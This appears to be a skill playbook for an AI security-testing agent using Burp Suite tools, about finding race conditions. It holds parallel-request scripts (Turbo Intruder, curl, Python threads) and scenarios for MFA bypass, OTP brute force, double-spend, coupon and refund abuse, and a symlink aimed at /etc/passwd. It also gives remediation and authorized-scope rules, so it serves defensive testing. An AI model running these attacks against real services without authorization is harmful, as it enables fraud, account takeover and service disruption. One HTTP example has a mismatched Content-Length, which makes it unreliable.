---
skill: race-conditions
name: Race Conditions Testing
version: 1.0.0
category: logic
severity: high
owasp: [A04:2021]
cwe: [CWE-362, CWE-367, CWE-364]
tags: [vapt, race, toctou, concurrency, single-packet, last-byte-sync]
mcp_tools: [send_http1_request, send_http2_request, get_proxy_history, get_sitemap, set_active_editor_contents, send_burp_collaborator, get_burp_collaborator_interactions]
inputs: [target, endpoints, test_user, parallel_count]
outputs: [findings.json, poc/, evidence/]
---

# Race Conditions

## Purpose
Detect concurrency bugs — TOCTOU (time-of-check to time-of-use),
resource contention, and race conditions in authentication, business
logic, and file operations. Enables MFA bypass, coupon reuse, balance
double-spend, rate-limit bypass, and more.

## When to Use
- Any state-changing endpoint where concurrent requests could both
  succeed.
- MFA / OTP verification.
- Coupon / promo code redemption.
- Balance / credit / wallet operations.
- Order placement / payment.
- Vote / rating / review.
- Like / follow / notification.
- Invitation acceptance.
- Account merge / transfer.
- File upload / extraction.
- Rate-limit protected endpoints (test bypass via parallel).
- Any endpoint with a check-then-act pattern.

## Preconditions & Signals
- Endpoint has state (DB row, file, counter, balance).
- Check-then-act pattern in code (read → validate → write).
- Locking absent or insufficient (no `SELECT ... FOR UPDATE`, no
  atomic operations).
- Multiple concurrent requests can hit the endpoint.
- No optimistic locking (no `version` field / ETag).
- Cache race (cache read/write).
- File system race (TOCTOU).

## Agent Workflow

### Phase 0 — Identify race candidates
1. **Enumerate endpoints** via `get_proxy_history` + `get_sitemap`.
2. **Classify state-changing endpoints**:
   - Auth: login, MFA verify, password change, logout, session rotate.
   - Business: order, coupon, balance, credit, transfer, refund,
     vote, rating, review, invitation, subscription.
   - File: upload, extract, delete, rename.
   - Rate limit: any endpoint with rate limiting.
3. **Identify check-then-act**:
   - Any endpoint that reads state before writing.
   - Any endpoint that increments a counter.
   - Any endpoint that uses a token once.
   - Any endpoint with a limit (e.g., "5 attempts").

### Phase 1 — Attack methodology
4. **Race toolkit**:
   - **Burp Repeater "send group in parallel"** — parallel requests
     from same request.
   - **Turbo Intruder** — many concurrent requests.
   - **Single-packet attack** (2023 James Kettle) — all requests in
     one TCP packet (TCP-level race).
   - **Last-byte sync** — send requests up to 1 byte before completion,
     then complete all simultaneously.
   - **HTTP/2 single-packet** — multiple streams in one HTTP/2 packet
     (more reliable).
5. **Parallel request count** — start with 2, then 5, then 10, then
   20; observe race window.
6. **Timing** — all requests should hit server within microseconds.
   - Use single-packet attack for precision.
   - Use last-byte sync for HTTP/1.1 without single-packet tool.
   - For HTTP/2, use single-packet over HTTP/2.
7. **Observe** — count how many requests succeed vs fail.
   - 2 successes where 1 expected → race confirmed.
   - Both succeed when 1 should → confirmed.
   - Both fail → try other counts / timing.

### Phase 2 — Common race scenarios

#### Auth race — MFA bypass
8. **Parallel login + MFA verify** — send both simultaneously:
   - Login request (password step).
   - MFA verify request (OTP).
   - If MFA verify succeeds before login completes → race.
9. **Multiple OTP attempts in parallel** — send 100 OTPs at once.
   - Rate limit bypassed.
   - One OTP accepted → brute force.
10. **OTP reuse** — send same OTP twice in parallel.
    - Both accepted → reuse race.
11. **Session creation** — parallel login creates two sessions with
    same pre-MFA state.

#### Business logic race
12. **Coupon reuse** — parallel coupon redemption:
    - Send N requests with same coupon.
    - Multiple succeed → coupon multi-use (race).
13. **Coupon stacking** — parallel apply two coupons.
    - Both applied → stacking bypass.
14. **Balance double-spend** — parallel transfers:
    - Send N transfer requests from account with balance X.
    - Multiple succeed → double-spend.
15. **Order quantity** — parallel order with quantity N.
    - Stock check passes for both.
16. **Limit bypass** — parallel requests exceed limit:
    - "Max 5 per user" — parallel 10 requests.
    - All succeed → limit bypass.
17. **Refund abuse** — parallel refund requests.
    - Multiple refunds for same order → refund race.
18. **Vote / rating** — parallel votes.
    - Multiple votes from same user → vote race.
19. **Invitation** — parallel invitation acceptance.
    - Multiple acceptances → race.
20. **Account merge** — parallel merges.
    - Multiple merges → race.
21. **Free trial** — parallel signups.
    - Multiple trials → trial race.

#### Rate limit bypass
22. **Parallel rate limit check** — send N parallel requests:
    - If rate limit allows 5/sec, send 100 in 100ms.
    - All accepted → rate limit bypassed.
23. **Race between reset and use** — trigger rate-limit reset
    (e.g., successful login) + use in parallel.

#### File race — TOCTOU
24. **Symlink race** — race between symlink creation and file open.
    - Upload symlink + access in parallel.
25. **File exists + read** — race between `file_exists` and `open`.
26. **Temp file** — predictable temp file name race.

#### Cache race
27. **Cache poison race** — parallel request sets cache.
28. **Cache stampede** — many misses simultaneously → all fetch
    origin.

#### Session race
29. **Session race** — parallel login creates sessions with same
    ID.
30. **Logout race** — parallel logout + use session → session
    reused.
31. **Password change race** — parallel password change + login.
    - Old password works after change (race).
    - New password accepted before change completes.

#### Login race
32. **Username enumeration race** — different messages for parallel
    valid / invalid.
33. **Rate limit + login race** — parallel logins bypass lockout.

#### Admin race
34. **Role change race** — parallel role change + authz check.
    - Admin action succeeds even after demotion.
35. **Permission revoke race** — parallel revoke + use.
    - Permission used after revoke (race).

#### Inventory race
36. **Stock reserve race** — parallel orders.
    - Both reserve last item → oversell.
37. **Inventory decrement race** — parallel decrements.

#### Coupon race (advanced)
38. **Coupon apply + checkout** — parallel.
    - Both apply and check out.
39. **Coupon expand** — parallel apply different coupons.
    - Both accepted (stacking bypass).

#### Multi-step race
40. **Step skip race** — parallel step 1 + step 3 (skip step 2).
    - Step 3 succeeds before step 2 completes.

### Phase 3 — Confirm & evidence
41. **Success criteria** — count parallel successes.
    - 1 expected → 2+ actual = race.
    - 0 expected → 1 actual = race.
    - N expected → N+1 actual = race.
42. **Stability** — repeat 3-5 times; success rate must be
    consistent (e.g., 60% of attempts).
43. **Evidence** — timestamps of all requests, count of successes,
    response bodies, sequence diagram.

### Phase 4 — Combine with other skills
44. **MFA race** — cross-ref `25-mfa-bypass`.
45. **Business logic race** — cross-ref `99-business-logic-vulnerabilities`.
46. **Rate limit race** — cross-ref `22-brute-force-protection-bypass`.
47. **Session race** — cross-ref `48-session-fixation` /
    `69-session-not-invalidated-after-password-change`.
48. **File race** — cross-ref `84-arbitrary-file-write` / `86-zip-slip`.

## Payload Library

**Single-packet attack (HTTP/1.1)**
```
[Craft request A]
GET /coupon HTTP/1.1
Host: target
Content-Length: 10

coupon=SAVE10

[Craft request B]
GET /coupon HTTP/1.1
Host: target
Content-Length: 10

coupon=SAVE10

[Send both in ONE TCP packet — last-byte sync:
 prepare both, hold last byte, send both last bytes together]
```

**Single-packet attack — last-byte sync technique (Burp Repeater)**
```
1. Add 2 requests to a Repeater tab group.
2. Set "Send group in parallel" with:
   - mode: single-packet attack
   - HTTP version: 1.1
3. Send.
```

**Single-packet attack — HTTP/2 (more reliable)**
```
1. Add 2+ requests to Repeater group.
2. Set "Send group in parallel" with:
   - mode: single-packet attack
   - HTTP version: 2
3. Requests are multiplexed in one HTTP/2 packet.
```

**Turbo Intruder — race script**
```python
# Turbo Intruder Python script for race
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=10,
        requestsPerConnection=100,
        pipeline=False
    )
    for i in range(20):
        engine.queue(target.req, gate='race1')
    engine.openGate('race1')
```

**Turbo Intruder — last-byte sync**
```python
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=1,
        requestsPerConnection=100,
    )
    for i in range(20):
        engine.queue(target.req, gate='race1')
    engine.openGate('race1')
```

**Parallel requests via curl**
```bash
# Multiple parallel
for i in {1..20}; do
  curl -X POST https://target/coupon \
    -H "Cookie: session=$SESSION" \
    -d "code=SAVE10" &
done
wait
```
(Note: `&` not truly synchronous; use `xargs -P` or better tools.)

**Parallel via xargs**
```bash
seq 1 20 | xargs -P 20 -I {} curl -X POST https://target/coupon \
  -H "Cookie: session=$SESSION" \
  -d "code=SAVE10"
```

**Race with Python requests + threading**
```python
import requests, threading

def fire():
    requests.post('https://target/coupon',
        cookies={'session': SESSION},
        data={'code': 'SAVE10'})

threads = [threading.Thread(target=fire) for _ in range(20)]
for t in threads: t.start()
for t in threads: t.join()
```

**Race scenario — coupon reuse**
```
POST /coupon/apply
{"code": "SAVE10"}

×20 in parallel (single-packet)

Expected: 1 success, 19 fails ("code already used")
Actual (vulnerable): 2+ succeed
```

**Race scenario — balance double-spend**
```
POST /transfer
{"to": "attacker", "amount": 100}

×20 in parallel

Balance: 100
Expected: 1 transfer succeeds (balance goes to 0), 19 fail
Actual (vulnerable): 2+ succeed (balance goes negative or overdrawn)
```

**Race scenario — MFA bypass**
```
Step 1: POST /login {user, pass} ×5 in parallel
Step 2: POST /mfa/verify {otp: "000000"} ×5 in parallel
(simultaneous)
Expected: 0 succeed (OTP wrong)
Actual: MFA bypassed?
```

**Race scenario — rate limit bypass**
```
POST /login with wrong password ×100 in parallel.
Expected: 5 attempts, then 429.
Actual: 100 accepted → rate limit bypass.
```

**Race scenario — OTP brute force**
```
POST /mfa/verify {otp: "000000"} ×100 in parallel
POST /mfa/verify {otp: "000001"} ×100 in parallel
...
(All requests in one packet, before rate limit counts)
```

**Race scenario — order quantity**
```
POST /order {item: "widget", quantity: 10} ×10 parallel
Stock: 5

Expected: 1 order succeeds (or 0), others fail
Actual: 2+ succeed (oversold)
```

**Race scenario — refund**
```
POST /refund {order_id: 123} ×10 parallel

Expected: 1 refund
Actual: 2+ refunds
```

**Race scenario — vote**
```
POST /vote {post_id: 456, value: 1} ×10 parallel

Expected: 1 vote
Actual: 2+ votes
```

**Race scenario — invitation accept**
```
POST /invite/accept {token: abc} ×10 parallel

Expected: 1 accept
Actual: 2+ accepts
```

**Race scenario — password change**
```
POST /password/change {old, new} ×5 parallel
POST /login {old_pass} ×5 parallel (simultaneous)

Expected: after password change, old pass rejected
Actual: race window where old pass still accepted
```

**Race scenario — file write TOCTOU**
```
1. Upload symlink "link" → /etc/passwd (via zip slip /86).
2. Parallel: access link while writing.
```

**Race scenario — session fixation via logout**
```
POST /logout ×5 parallel
GET /dashboard ×5 parallel (simultaneous)

Expected: after logout, session invalid
Actual: some GET succeed after logout
```

**Race scenario — multi-step skip**
```
Step 1: POST /register {user, pass} ×5 parallel
Step 3: POST /verify-email {token} ×5 parallel (skip step 2)

Expected: step 3 fails (no email sent)
Actual: step 3 succeeds
```

**Race scenario — cart manipulation**
```
POST /cart/add {item: A, quantity: 1} ×5 parallel
GET /cart

Expected: quantity=1
Actual: quantity=5 (all added — cart race)
```

**Race scenario — inventory decrement**
```
POST /stock/reserve {item: A} ×10 parallel
Expected: 1 reserved (stock=0 after)
Actual: 2+ reserved (stock goes negative)
```

**Race scenario — password reset token reuse**
```
POST /reset {token: abc, password: new1} ×5 parallel
POST /reset {token: abc, password: new2} ×5 parallel

Expected: 1 success
Actual: 2+ succeed (token reused)
```

**Race scenario — invite code reuse**
```
POST /invite/redeem {code: INVITE} ×10 parallel

Expected: 1 redeem
Actual: 2+ redeem
```

**Race scenario — email verification**
```
POST /verify {token: abc} ×10 parallel

Expected: 1 verify
Actual: 2+ verify (each triggering email / side effect)
```

**Race scenario — refresh token rotation**
```
POST /refresh {refresh_token: R} ×10 parallel

Expected: 1 succeeds (R rotated to R2), 9 fail
Actual: 2+ succeed (multiple R2 issued)
```
(Cross-ref `74-refresh-token-mismanagement`.)

**Race scenario — login rate limit**
```
POST /login {user, pass} ×100 parallel
Expected: 5 attempts then 429
Actual: 100 accepted
```
(Cross-ref `22-brute-force-protection-bypass`.)

**Race scenario — 2FA enrollment**
```
POST /mfa/enroll {secret: A} ×5 parallel
POST /mfa/enroll {secret: B} ×5 parallel
Actual: race allows enrolling multiple MFA devices.
```

**Race scenario — account takeover via email change**
```
POST /email/change {new: attacker@example.com} ×5 parallel
POST /email/verify {token: X} ×5 parallel

If both succeed → email changed to attacker + verified.
```

**Race scenario — subscription / plan change**
```
POST /subscription/upgrade {plan: pro} ×5 parallel
POST /subscription/cancel ×5 parallel

If race → got pro without payment or duplicate charge.
```

**Race scenario — checkout payment**
```
POST /checkout/pay {amount: 100} ×5 parallel
POST /checkout/pay {amount: 100} ×5 parallel

Expected: 1 charge
Actual: 2+ charges (overcharge user — usually attacker hurts user)
```

**Race scenario — referral reward**
```
POST /referral/redeem {code: ABC} ×10 parallel

Expected: 1 reward
Actual: 2+ rewards
```

**Race scenario — unlock feature**
```
POST /feature/unlock {feature: premium} ×5 parallel

Expected: 1 unlock
Actual: 2+ unlocks
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| 2+ successes where 1 expected | Race confirmed |
| 0 expected → 1+ success | Race confirmed |
| Balance goes negative | Double-spend confirmed |
| Multiple charges | Payment race confirmed |
| Multiple votes / likes | Vote race confirmed |
| Multiple coupon uses | Coupon race confirmed |
| MFA bypassed | Auth race confirmed |
| Rate limit bypassed | Rate limit race confirmed |
| Multiple password resets | Token race confirmed |
| Multiple refresh tokens issued | Refresh race confirmed |

## False Positives
- Endpoint is idempotent (retries return same result — not a race).
- Endpoint intentionally allows multiple actions (e.g., multiple likes
  from different users).
- Test fires too fast / too slow (timing off).
- Server handles concurrency correctly (locking works).
- Test artifact from load balancer retry.
- 429 rate limit only triggers after N attempts (test N+1).
- WAF rate limit triggered before race.

## Burp MCP Hooks
- `get_proxy_history` + `get_sitemap` for candidate endpoints.
- `set_active_editor_contents` — **required** for building parallel
  request groups. Burp Repeater's "Send group in parallel" is the
  primary tool.
- `send_http1_request` / `send_http2_request` for individual requests.
- **Single-packet attack**: use Burp Repeater's group parallel send
  with single-packet mode.
- **Last-byte sync**: Repeater mode (HTTP/1.1).
- **HTTP/2 single-packet**: Repeater group send with HTTP/2.
- **Turbo Intruder**: if MCP exposes `set_task_execution_engine_state`,
  use Intruder for large races.
- **Multiple requests may need different auth contexts** — maintain
  cookie jars; if MCP supports per-request cookies, include them.
- `send_burp_collaborator` for OOB (some races trigger email /
  webhook — OOB confirms).
- `get_burp_collaborator_interactions` to confirm.

**Caveat**: Burp MCP tools may not directly support parallel request
groups — check MCP server capabilities. If not, use Repeater manually
(Burp UI) or use a Python script with threading via `send_http1_request`
in tight loop.

## Reporting
Endpoint, technique (single-packet / last-byte sync / parallel
requests), payload, parallel count, success count, evidence (response
bodies, timing diagram), impact (MFA bypass, double-spend, coupon
abuse, rate limit bypass), CVSS.

## Remediation
- Use database transactions with proper isolation (`SERIALIZABLE`,
  `SELECT ... FOR UPDATE`).
- Use atomic operations (increment/decrement in single query).
- Use optimistic locking (`version` field, ETag).
- Use pessimistic locking (row-level locks).
- Idempotency keys for payment / state-changing operations.
- Atomic compare-and-swap (CAS) for balance / inventory.
- Rate limiting with atomic counters.
- One-time tokens with atomic consumption (mark as used in same
  transaction as validation).
- Database unique constraints for one-time resources.
- Distributed locks (Redis SETNX, etc.) for critical sections.
- Serialize MFA verification per user.
- Do not trust "check then act" — make checks atomic with actions.
- Test concurrency in CI (load tests).

## Safety & Rules
- Authorized scope only.
- Use test account.
- **Do not** trigger real financial loss — use test endpoints /
  test accounts / staging.
- **Do not** trigger real coupon abuse on production — use test
  coupons.
- **Do not** cause real DoS — limit parallel count to reasonable N
  (e.g., 20).
- **Do not** execute multiple charges on real payment methods.
- Stop at proof of race.
- Clean up test artifacts (refund any accidental charges).
- Log every request.
- **Coordinate with client** for production race tests — race
  conditions affect other users' state.

## References
- James Kettle (PortSwigger): "Smashing the state machine" (2023) —
  single-packet attack
- CWE-362 / CWE-367 / CWE-364
- PortSwigger: "Race conditions"
- "Last-byte sync" research
- "Race conditions in web apps" research

## Card

```markdown
---
skill: race-conditions
card: true
full: full/98-race-conditions.md
severity: high
---
# Race Conditions — Card

## Purpose
Concurrency bugs — TOCTOU, resource contention, auth / business
logic races.

## Load when
- State-changing endpoint (coupon, balance, order, vote, MFA, rate
  limit)
- Check-then-act patterns
- Any endpoint with a limit
- Parallel requests possible

## Signals
- Counter / balance / limit / stock
- MFA verify, coupon, refund, vote, invite, subscribe
- Rate limit
- "Only once" token

## Top scenarios
| Race | Attack |
|---|---|
| Coupon reuse | 20× POST /coupon/apply in parallel |
| Balance double-spend | 20× POST /transfer in parallel |
| MFA bypass | Login + MFA verify in parallel |
| OTP brute force | 100× POST /mfa/verify in parallel |
| Rate limit bypass | 100× POST /login in parallel |
| Order oversell | 10× POST /order in parallel |
| Vote/review | 10× POST /vote in parallel |
| Refund abuse | 10× POST /refund in parallel |
| Token reuse | 5× POST /reset in parallel |
| Refresh rotation | 10× POST /refresh in parallel |

## Toolkit
- **Burp Repeater "Send group in parallel"** (single-packet attack)
  — primary tool
- **HTTP/2 single-packet** — more reliable
- **Last-byte sync** — HTTP/1.1 without single-packet
- **Turbo Intruder** — large races
- **Python threading** — fallback

## MCP tools
`set_active_editor_contents` — **required** for parallel group send.
`send_http1_request` / `send_http2_request`, `send_burp_collaborator`.

**Caveat:** Burp MCP may not support parallel groups directly.
Use Repeater UI manually or Python threading.

## Confirmed when
- 2+ successes where 1 expected → confirmed
- 0 expected → 1+ success → confirmed
- Repeat 3-5 times, consistent rate

## Load full skill for
- Full single-packet attack technique
- Turbo Intruder scripts
- Full scenario catalogue (40+)
- Fix patterns (transactions, locking, idempotency)

## Cross-refs
- MFA bypass → `25` · Rate limit → `22`
- Business logic → `99`
- Session race → `48` · Refresh → `74`
- Payment race → `99`
```